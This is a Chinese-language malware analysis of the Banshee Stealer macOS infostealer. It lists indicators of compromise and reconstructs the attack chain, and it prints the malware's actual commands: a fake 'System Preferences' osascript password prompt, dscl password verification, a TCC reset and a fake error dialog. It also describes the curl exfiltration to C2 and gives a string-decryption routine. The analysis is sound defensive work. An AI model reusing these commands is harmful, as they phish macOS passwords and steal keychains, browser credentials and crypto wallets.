# [事件] Banshee Stealer伪装浏览器与通讯软件调用系统设置密码弹窗窃取钥匙串案

* **攻击类型**：高危权限诱导 · macOS 信息窃密木马（`osascript` 伪造「系统偏好设置（System Preferences）」密码输入弹窗欺诈 + 钓鱼站点/GitHub 投毒侧载）
* **活跃时间与地区**：2024 年 7 月 18 日（Telegram 频道以 $2,999 开售）→ 2024 年 8 月 13–15 日（XSS 与 Exploit 地下论坛以月租 $1,500 推广 Stealer-as-a-Service；Elastic Security Labs 8 月 15 日披露其月租定价 $3,000）→ 2024 年 8 月 26–28 日（招募 2 名高分成联盟成员，利润分成由 50% 提至 60%–65%）→ 2024 年 9 月 26 日（引入仿苹果 XProtect 字符串加密算法的新版本，在 VirusTotal 逃逸主流杀软检测逾 2 个月）→ 2024 年 10 月 17 日–11 月 14 日（作者以 1 BTC 后降至 $30,000 兜售项目，期间 10 月 18–21 日、10 月 31 日及 11 月 3 日先后发动 3 波 GitHub 仓库投毒，每波约 9 个各获 10–30 颗星的仿冒仓库）→ 2024 年 11 月 23–24 日（源码在 XSS 泄露，作者次日关停服务）→ 2024 年 12 月 3 日及以后（Check Point 累计观测 26+ 场加密字符串新版活动，持续通过高仿钓鱼站点投毒，并于 2025 年 1 月 9 日披露完整分析）。波及全球 macOS（x86_64 与 ARM64 架构，2024 年全球约 1.004 亿 macOS 用户，占 PC 市场 15.1%）及 GitHub 双平台投毒中的 Windows 用户；早期版本检测到系统首选语言含 `ru`（俄语）时自动退出，9 月新版移除语言排除检查。
* **涉事软件与样本**：
  * **恶意家族**：Banshee Stealer（C++ 编写，通用二进制支持 x86_64 / ARM64）；GitHub 双平台投毒活动同步分发 Windows 端 Lumma Stealer。
  * **伪装应用与投毒载体**：仿冒 Telegram（`Telegram.dmg`）、Chrome、TradingView（`TradingView.dmg`）、Zegent、Parallels、Solara、CryptoNews、MediaKIT（`MediaKIT.dmg`）、Contract（`Contract.dmg`）及 Adobe 图像/视频编辑破解软件；GitHub 波次投放 `Software_Installation_Tool.v3.2.zip`（内含 `Setup_V3.2.dmg` / `Setup_V3.0.dmg`）、`install_setup_v1.2.0.dmg`（与 Windows 端 `Project_v1.2.0.zip` 同页分发）、`Soft.Install.v1.4.zip`（内含 `Installer.dmg`，对应 Windows 端 `ExtraModes_v1.6.zip` / `Setup.exe`）。
  * **钓鱼域名与投毒仓库**：`hxxps://api7[.]cfd/testet123t/Telegram.dmg`、`hxxps://coincapy[.]com/zx/`、`hxxps://fotor[.]software/MediaKIT`、`hxxps://fotor[.]software/MacOS/Collaboration`、`hxxps://github[.]com/ArvendraChhonkar/todo/releases/download/macosandwindows/`。
  * **C2 与外网探测地址**：Banshee C2 `http://45.142.122[.]92/send/`、`hxxp://41[.]216[.]183[.]49/api/send/`（Django/FastAPI 中继架构）；IP 探测接口 `freeipapi.com`、`api.ipify.org`；关联 Lumma C2 `authorisev[.]site`、`contemteny[.]site`、`dilemmadu[.]site`、`faulteyotk[.]site`、`forbidstow[.]site`、`goalyfeastz[.]site`、`opposezmny[.]site`、`seallysl[.]site`、`servicedny[.]site`、`hxxps://steamcommunity[.]com/profiles/76561199724331900`。
  * **战役 ID（`BUILD_ID`）**：`7hsaHicTxe25WLb38j6RTPZfJDmkIB`（第 1 波）、`K1WDRRD8E2dHM7i2WFSHyN4DKG3v7q`（第 2 波）、`KAriWgOCQrqvyRSnPOnaE6UUBWjELA`（第 3 波）。
  * **样本哈希（SHA-256）**：
    * Banshee 早期样本（Elastic）：`11aa6eeca2547fcf807129787bec0d576de1a29b56945c5a8fb16ed8bf68f782`
    * Banshee 加密字符串版（Check Point）：`00c68fb8bcb44581f15cb4f888b4dec8cd6d528cacb287dc1bdeeb34299b8c93`、`ce371a92e905d12cb16b5c273429ae91d6ff5485dda04bfedf002d2006856038`、`d04f71711e7749a4ff193843ae9ce852c581e55eaf29b8eec5b36c4b9c8699c2`
    * macOS 归档发布包：`cdfbcb3d850713c49d451b3e80fb8507f86ba4ad9385e083c2a2bf8d11adc4fb`、`1dcf3b607d2c9e181643dd6bf1fd85e39d3dc4f95b6992e5a435d0d900333416`、`d8ecc92571b3bcd935dcab9cdbeda7c2ebda3021dda013920ace35d294db07be`
    * 关联 Lumma Stealer：`3bcd41e8da4cf68bb38d9ef97789ec069d393306a5d1ea5846f0c4dc0d5beaab`、`b978c70331fc81804dea11bf0b334aa324d94a2540a285ba266dd5bbfbcbc114`
  * **高危权限与目标资产**：macOS 管理员开机密码（用于解密 `/Library/Keychains/login.keychain-db`）、AppleEvents（Finder/Notes/Safari 受保护目录访问，失败后调用 `tccutil reset AppleEvents` 重试至多 30 次）、9 款浏览器凭据与 Cookie、约 100 款浏览器扩展（含 `authenticator.cc` 2FA）、7 款桌面加密钱包（Exodus、Electrum、Coinomi、Guarda、Wasabi Wallet、Atomic、Ledger）、苹果备忘录数据库 `NoteStore.sqlite` 及桌面/文稿目录敏感文档。

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：钓鱼站点 User-Agent 识别与 GitHub 养号仓库精准引流

* **行为序列与强迫交互**：
  1. 攻击者通过两类主力渠道吸引寻求破解软件、交易工具或聊天客户端的受害者：其一是先注册空壳 GitHub 仓库并刷出 10–30 颗星、静置约两周养号成熟后，再提交 README 更新并重定向至 `github.io` 下载页或直接挂载 Releases 恶意包（如 `Setup_V3.2.dmg`、`install_setup_v1.2.0.dmg`、`Installer.dmg`），部分波次同时提供 Windows（Lumma Stealer）与 macOS（Banshee Stealer）双端按钮；其二是搭建高仿软件官网与虚假 Telegram 聊天界面（如 `api7[.]cfd/testet123t/`）。
  2. 在钓鱼站点变体中，前端脚本通过 `ipapi.co/json/` 采集访客 IP 与国家，并解析 `navigator.userAgent` 判断操作系统：若为移动设备（iPhone/iPad/iPod/Android）则跳转 `mobile.html`；若为 Windows 或 Linux 则隐藏恶意下载链接；仅当识别为非移动端的 macOS（`Macintosh`）访问时，才展示安装指引并通过 `sendNotification.php` 向攻击者回传访客上线通知，点击验证按钮（`.verify-trigger`）后提供 `.dmg` 下载链接。
* **真实诱骗原话 / 界面文案**：

> **【钓鱼网页 User-Agent 筛选按钮与告警回传文案】**
> * `"Download for Windows"`（直译：「下载 Windows 版」，对应链接 `Project_v1.2.0.zip`）
> * `"Download for macOS"`（直译：「下载 macOS 版」，对应链接 `install_setup_v1.2.0.dmg`）
> * `"MacOS user is being shown stealer installation instructions:\n- OS: ${os}\n- Country: ${data.country_name || 'Unknown'}\n- IP: ${data.ip || 'Unknown'}"`（直译：「正在向 macOS 用户展示窃密木马安装说明：操作系统/国家/IP」）

#### 阶段 2：诱导运行 DMG 安装器、反调试检测与静默静音

* **行为序列与强迫交互**：
  1. 受害者依据页面安装引导打开下载的 `.dmg` 磁盘映像（如 `Telegram.dmg`、`TradingView.dmg`、`Setup_V3.2.dmg`）并运行其中的可执行程序。
  2. 木马启动后首先执行环境与反分析检查：早期版本通过 `sysctl` 检测调试器、执行 `system_profiler SPHardwareDataType | grep 'Model Identifier'` 排查是否包含 `Virtual`（虚拟机），并调用 `CFLocaleCopyPreferredLanguages` 检查首选语言是否含 `ru`（若为俄语系统则终止退出）；9 月升级后的加密字符串版本则移除俄语排查，改用两次 `fork()` 与 `setsid()` 脱离调试器并转为后台守护进程，同时执行 `killall Terminal` 关闭已打开的终端窗口，检测根目录 `rwx` 权限并将 `stdin`、`stdout`、`stderr` 全部重定向至 `/dev/null` 以实现完全静默运行。
  3. 在执行 AppleScript 文件抓取前，木马先下发 `osascript -e 'set volume with output muted'` 静默关闭系统扬声器音量，防止后续系统调用或界面弹窗提示音引起受害者警觉；并在 `/tmp/` 下创建随机 10 字符临时目录（`/tmp/$rand10char_dir/`）汇总战利品。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

#### 阶段 3：调用 `osascript` 伪造「System Preferences」密码弹窗强迫鉴权

* **行为序列与强迫交互**：
  1. 为突破 macOS 钥匙串解密与高权限目录访问限制，木马通过内置 `osascript` 命令直接调用系统对话框引擎，在桌面顶层弹出标题为 `"System Preferences"`（系统偏好设置）并附带黄色警告图标（`with icon caution`）的输入密码框（`with hidden answer` 掩码隐藏输入）。
  2. 对话框声称「要启动该应用程序，您需要更新系统设置」，要求受害者输入当前 macOS 登录密码（弹窗超时时间为 30 秒：`giving up after 30`）。
  3. 受害者一旦输入密码并确认，木马立即在后台调用原生目录服务命令 `dscl /Local/Default -authonly <user> <pass>`（早期版本为 `dscl Local/Default -authonly <username> <password>`）离线校验密码真伪；验证通过后，早期版本将明文密码写入 `/Users/<username>/password-entered`，新版将其写入 `/tmp/$rand10char_dir/system_info.json`。
  4. 为掩饰文件窃取完毕后软件未正常打开的异常，木马在末尾再次弹出图标为停止标志（`with icon stop`）的伪造 `"System Error"` 提示框，谎称「此系统不支持运行此应用程序」，诱导受害者误以为仅仅是软件版本不兼容而放弃追查。
* **真实诱骗原话 / 界面文案**：

> **【macOS `osascript` 伪造系统设置索密弹窗】**
> * 标题：`"System Preferences"`（直译：「系统偏好设置」）
> * 正文：`"To launch the application, you need to update the system settings \n\nPlease enter your password."`（直译：「要启动该应用程序，您需要更新系统设置。请输入您的密码。」）
>
> **【收尾掩饰用虚假系统报错弹窗】**
> * 标题：`"System Error"`（直译：「系统错误」）
> * 正文：`"This system does not support running this application."`（直译：「此系统不支持运行此应用程序。」）

#### 阶段 4：TCC 重置收割钥匙串、9 款浏览器、百余扩展及加密钱包

* **行为序列与强迫交互**：
  1. 木马将 AppleScript 写入 `/tmp/tempAppleScript`（新版写入 `/tmp/$rand13char`）执行文件收割，通过 `Finder` 复制 Safari Cookie（`Cookies.binarycookies`）、苹果备忘录数据库（`NoteStore.sqlite`）及桌面（`Desktop`）和文稿（`Documents`）目录下小于 51,200 字节的 `.txt`、`.docx`、`.rtf`、`.doc`、`.wallet`、`.keys`、`.key` 文件至 `FileGrabber` 目录；若 AppleEvents 自动化权限授权失败，木马最多循环重试 30 次，且每次重试前调用 `tccutil reset AppleEvents` 重置 TCC 权限状态迫使弹窗重新触发。
  2. 复制 `/Library/Keychains/login.keychain-db` 至临时目录 `Passwords/`，结合阶段 3 骗取的管理员登录密码即可离线解密全部系统保存密码。
  3. 遍历收割 9 款浏览器（Chrome、Firefox、Brave、Edge、Vivaldi、Yandex、Opera、OperaGX、Safari）的历史记录、Cookie 与登录凭据，重点刮取约 100 款浏览器扩展数据（含 `authenticator.cc` 两步验证扩展 `bhghoamapcdpbohphigoooaddinpkbai` 及 MetaMask、Phantom、Keplr、Trust Wallet 等主流 Web3 钱包插件）以及 7 款桌面钱包客户端（Exodus、Electrum、Coinomi、Guarda、Wasabi Wallet、Atomic、Ledger），存入 `Browsers/` 与 `Wallets/`。
  4. 收集软硬件摘要（`system_profiler SPSoftwareDataType SPHardwareDataType`）与外网 IP（`freeipapi.com` / `api.ipify.org`）连同 `BUILD_ID` 写入 `system_info.json`，使用 `ditto` 将临时目录压缩为 ZIP，以 `BUILD_ID` 为密钥进行 XOR 加密并 Base64 编码后封装至 `output.json`（键名 `data`），最终通过 `curl -X POST -H "Content-Type: application/json" --data` 外传至 C2 服务器或 FastAPI/Django 中继节点，最后解除系统静音。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

---

### 真实样本静态逆向与代码对抗特征

* **工程源码模块泄露（早期无混淆版本 C++ 符号）**：
  * `Controller.cpp`：负责核心调度、反调试、系统语言检测、数据汇总与外传。
  * `Browsers.cpp`：遍历采集 Chrome、Brave、Edge、Vivaldi、Yandex、Opera 等 9 款浏览器及约 100 个钱包/2FA 扩展目录。
  * `System.cpp`：执行 `system_profiler` 与 AppleScript 弹窗索密及 `dscl` 验密。
  * `Tools.cpp`：目录创建、`ditto` 压缩与加密辅助函数。
  * `Wallets.cpp`：遍历采集 7 款桌面加密货币钱包。
* **跨架构伪装弹窗与验密核心调用**：
```bash
# 1. 静默关闭系统输出音量
osascript -e 'set volume with output muted'

# 2. 伪造 System Preferences 弹窗诱骗输入 macOS 登录密码（带 30 秒超时与隐藏输入）
osascript -e 'display dialog "To launch the application, you need to update the system settings \n\nPlease enter your password." with title "System Preferences" with icon caution default answer "" giving up after 30 with hidden answer'

# 3. 调用本地目录服务校验用户输入密码的真实性
dscl /Local/Default -authonly <user> <pass>

# 4. AppleScript 权限失败时重置 TCC 记录并循环重试（最多 30 次）
tccutil reset AppleEvents

# 5. 收割完毕后伪造不兼容错误掩人耳目
osascript -e 'display dialog "This system does not support running this application." with title "System Error" buttons {"OK"} default button "OK" with icon stop'
```
* **“窃取”苹果 XProtect 字符串加密算法（2024 年 9 月新版对抗特征）**：
  * 为消除早期样本中明文字符串（如 `"No debugging, VM, or Russian language detected."`、扩展 ID、C2 URL）导致的静态查杀，新版直接复用 Apple XProtect Remediator 二进制中加密 YARA 规则的同款逐字节移位异或算法，使样本在 VirusTotal 上免杀逾 2 个月：
```python
def macos_xprotect_string_decryption(encrypted: bytes, encr_key: int) -> str:
    decrypted = "".join(
        chr((encr_key >> ((i * 8) & 0x38) & 0xFF) ^ encrypted[i])
        for i in range(len(encrypted))
    )
    return decrypted.partition("\x00")[0]
```
* **双 `fork()` 守护化反调试**：新版主进程调用 `fork()` 脱离父进程调试器并执行 `killall Terminal`，首层子进程调用 `setsid()` 脱离控制终端后再 `fork()` 生成终态守护进程，检查根目录 `rwx` 权限并将标准输入/输出/错误句柄全部重定向至 `/dev/null`。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [Beyond the wail: deconstructing the BANSHEE infostealer - Elastic Security Labs](https://www.elastic.co/security-labs/threat-command/beyond-the-wail)
  * [Banshee: The Stealer That Stole Code From MacOS XProtect - Check Point Research](https://research.checkpoint.com/2025/banshee-macos-stealer-that-stole-code-from-macos-xprotect)
* 本地真实样本总库归档（SHA-256 `1dcf3b607d2c9e181643dd6bf1fd85e39d3dc4f95b6992e5a435d0d900333416`）：`样本总库_All_Samples/01_高危权限诱导_Permission_Inducement/macOS/malicious_samples/raw_archives/AmosStealer_1dcf3b607d2c9e181643dd6bf1fd85e39d3dc4f95b6992e5a435d0d900333416.zip`
